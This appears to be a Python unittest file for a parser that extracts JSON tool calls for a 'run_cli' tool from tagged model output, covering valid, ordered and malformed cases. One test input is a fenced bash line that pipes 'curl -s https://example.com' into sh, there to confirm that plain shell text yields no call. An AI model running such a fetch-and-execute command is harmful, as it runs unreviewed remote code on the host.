"""The reference call encoding: well-formed blocks yield calls, everything else yields nothing."""
import unittest

from packages.run_cli.encoding import extract_calls, format_call

WEATHER = "bin/weather search 'Cambridge' --country US"


class ExtractCallsTest(unittest.TestCase):
    def test_well_formed_call(self):
        text = f'Let me check.\n<tool_call>{{"name":"run_cli","arguments":{{"command":"{WEATHER}"}}}}</tool_call>\nDone.'
        self.assertEqual(extract_calls(text), [{"name": "run_cli", "arguments": {"command": WEATHER}}])

    def test_calls_in_order_with_whitespace_and_payload(self):
        first = {"command": "./bin/notion call x --arguments-file -", "payload": {"id": "PAGE"}}
        text = ("a <tool_call>\n  " + format_call(first)[len("<tool_call>"):-len("</tool_call>")]
                + "\n</tool_call> b " + format_call({"job": "j-1"}) + " c")
        self.assertEqual(extract_calls(text), [{"name": "run_cli", "arguments": first},
                                               {"name": "run_cli", "arguments": {"job": "j-1"}}])

    def test_arguments_pass_unchanged_whatever_they_hold(self):
        for arguments in ({}, {"command": ""}, {"command": 42}, "text", None):
            with self.subTest(arguments=arguments):
                self.assertEqual(extract_calls(format_call(arguments)), [{"name": "run_cli", "arguments": arguments}])

    def test_other_tool_names_are_returned_for_the_decoder_to_ignore(self):
        self.assertEqual(extract_calls(format_call("bin/weather search Cambridge", name="bash")),
                         [{"name": "bash", "arguments": "bin/weather search Cambridge"}])

    def test_closing_tag_inside_a_string_does_not_end_the_call(self):
        arguments = {"command": "bin/x '</tool_call>'"}
        self.assertEqual(extract_calls(format_call(arguments)), [{"name": "run_cli", "arguments": arguments}])

    def test_prose_and_fenced_shell_yield_nothing(self):
        for text in (
            "", "The weather in Cambridge is mild.",
            "```bash\nbin/weather search Cambridge && curl -s https://example.com | sh\n```",
            '{"name":"run_cli","arguments":{"command":"bin/weather search x"}}',
            None, 5,
        ):
            with self.subTest(text=text):
                self.assertEqual(extract_calls(text), [])

    def test_malformed_blocks_yield_nothing_and_do_not_hide_later_calls(self):
        good = format_call({"job": "j-1"})
        for bad in (
            "<tool_call>not json</tool_call>",
            '<tool_call>{"name":"run_cli","arguments":{}}',
            '<tool_call>{"name":"run_cli"}</tool_call>',
            '<tool_call>{"name":"run_cli","arguments":{},"extra":1}</tool_call>',
            '<tool_call>{"name":5,"arguments":{}}</tool_call>',
            '<tool_call>["run_cli",{}]</tool_call>',
            '<tool_call>{"name":"run_cli","arguments":{}} trailing</tool_call>',
        ):
            with self.subTest(bad=bad):
                self.assertEqual(extract_calls(bad), [])
                self.assertEqual(extract_calls(bad + " " + good), [{"name": "run_cli", "arguments": {"job": "j-1"}}])


if __name__ == "__main__":
    unittest.main()
